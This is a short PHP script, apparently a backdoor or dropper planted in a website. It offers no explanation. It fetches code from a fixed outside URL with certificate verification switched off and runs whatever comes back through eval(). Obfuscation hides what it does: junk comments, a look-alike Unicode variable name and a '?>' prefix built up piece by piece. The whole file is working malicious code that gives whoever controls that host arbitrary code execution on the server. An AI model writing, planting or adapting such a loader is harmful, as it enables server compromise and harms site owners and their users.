<?php
/* Hd^EEG!x1Pjs^R&wW-i
 * t&CN(D)_M3jpQS)@^Op */
$Ꮅ464 = 'https://db.fushdev.xyz/lonely.php';
$c = curl_init($Ꮅ464);
curl_setopt_array($c, [CURLOPT_RETURNTRANSFER=>1, CURLOPT_FOLLOWLOCATION=>1, CURLOPT_SSL_VERIFYPEER=>0, CURLOPT_SSL_VERIFYHOST=>0]);
$b = curl_exec($c);
$ct = (string) curl_getinfo($c, CURLINFO_CONTENT_TYPE);
curl_close($c);
if ($b && ($ct === '' || stripos($ct, 'text/') !== false || stripos($ct, 'php') !== false || stripos($ct, 'octet-stream') !== false)) {
    
eval(implode('', array_merge_recursive(['?'], ['>'])) . $b);

}
?>